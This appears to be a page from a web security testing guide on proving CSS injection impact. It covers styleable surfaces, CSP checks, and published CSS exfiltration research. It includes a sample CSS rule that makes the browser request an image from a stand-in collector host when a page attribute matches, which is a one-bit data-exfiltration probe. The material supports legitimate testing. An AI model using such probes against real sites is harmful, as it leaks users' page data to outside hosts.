# CSS proof workbench

## Determine what the attacker can style

| Controlled surface | Useful question | Limit |
| --- | --- | --- |
| `style` attribute | Can a declaration on this element change its appearance or request a resource? Does this **same element** carry a relevant attribute? | No arbitrary selectors or `@import` within an attribute. `style-src-attr` can block the declaration. |
| `<style>` or stylesheet | Can rules match a marker attribute on the page or affect trusted UI outside the content container? | `style-src-elem`/`style-src` may block the sheet; sanitizers may prefix selectors. |
| Sanitized email/rich text | Does the submitted CSS survive, get rewritten, then mutate when read from CSSOM and serialized? | A historical sanitizer bypass is a version-specific lead. Compare the actual post-sanitizer CSS with the browser result. |

Start with a harmless visual rule and check computed style. Then, on a test page where `<div id="probe" data-csh="CSH_BLUE">` is visible, a selector request probe is:

```css
#probe[data-csh="CSH_BLUE"] {
  background-image: url("https://collector.example.test/mark?case=blue");
}
```

Replace the endpoint with one you control. A request containing the static word `blue` shows that the browser matched this attribute and fetched the image. It does **not** show that CSS dynamically inserted the attribute value into the URL. Repeat with `data-csh="CSH_RED"`: the request should disappear. If the sensitive attribute is on a hidden input, try matching it from a visible ancestor with `:has()`, for example `main:has(input[name="CSH_BLUE"])` targeting `main`; verify the actual DOM relationship and browser support. Do not rely on a background fetch from a `display:none` element.

For a declaration-only surface, PortSwigger's [2025 inline style research](https://portswigger.net/research/inline-style-exfiltration) showed `attr()` plus CSS `if()` selecting one of several fixed image URLs based on an attribute **on that element**. The published technique was Chromium-only at publication. The current [CSS `attr()` security rule](https://developer.mozilla.org/en-US/docs/Web/CSS/Reference/Values/attr#limitations_and_security) marks values derived from `attr()` as tainted and makes URL use invalid at computed-value time, including `image-set()`. In our Chromium 151 loopback check, the conditional selected the correct custom-property branch but the background computed to `none` and no image request occurred. Do not cite the older paper as a working present-day leak without an observed request in the target browser; `CSS.supports()` accepting the syntax is insufficient.

## Follow the policy and output

1. Record the effective policy and whether the style itself applied. Check `style-src-elem` for `<style>` or imported sheets and `style-src-attr` for a style attribute, then `style-src`/`default-src` fallbacks. Multiple enforced policies all apply.
2. For a `background-image` request, check `img-src`/`default-src`. For an imported stylesheet, check the style source restriction. A blocked request in DevTools is not data exposure.
3. Distinguish static OAST proof from data-dependent selection. Show matching and nonmatching marker states; preserve the actual request at your endpoint. A same-origin image request proves rendering, but an external leak needs a permitted external route.
4. For UI impact, inspect whether the rule can reach controls outside untrusted content. Show one concrete harmless test-account action after the normal victim trigger and compare with a baseline. Account for click requirements and style isolation such as iframe/shadow boundaries.

Sources: [MDN CSP directives](https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Content-Security-Policy), [PortSwigger blind CSS exfiltration](https://portswigger.net/research/blind-css-exfiltration).

## Disclosed research worth testing carefully

- [PortSwigger's blind CSS research](https://portswigger.net/research/blind-css-exfiltration) combines attribute selectors, `:has()`, conditional background requests, and stylesheet import chaining for unknown page structures. The chain requires CSS to reach relevant DOM attributes and its resource requests to leave the page. Its tooling is unnecessary for a first, one-bit marker proof.
- [PortSwigger's 2026 webmail research](https://portswigger.net/research/css-the-bomb-inside-your-inbox) shows several distinct effects: image proxy disagreements, CSSOM serialization that escaped a selector prefix in Fastmail, and styling of trusted UI through application CSS gadgets. Those are product- and version-specific observations. Reproduce the parser or UI boundary locally before testing a new target. The paper also explains why a generic `[value$=...]` “CSS keylogger” fails when typing updates only an input property.

The [local CSS/CSP exercise](../../../labs/EXERCISES.md#css-injection-and-csp-gates) compares matching, nonmatching, style-blocked, and image-blocked probes in Chromium. It uses only fixed lab markers and two loopback origins.
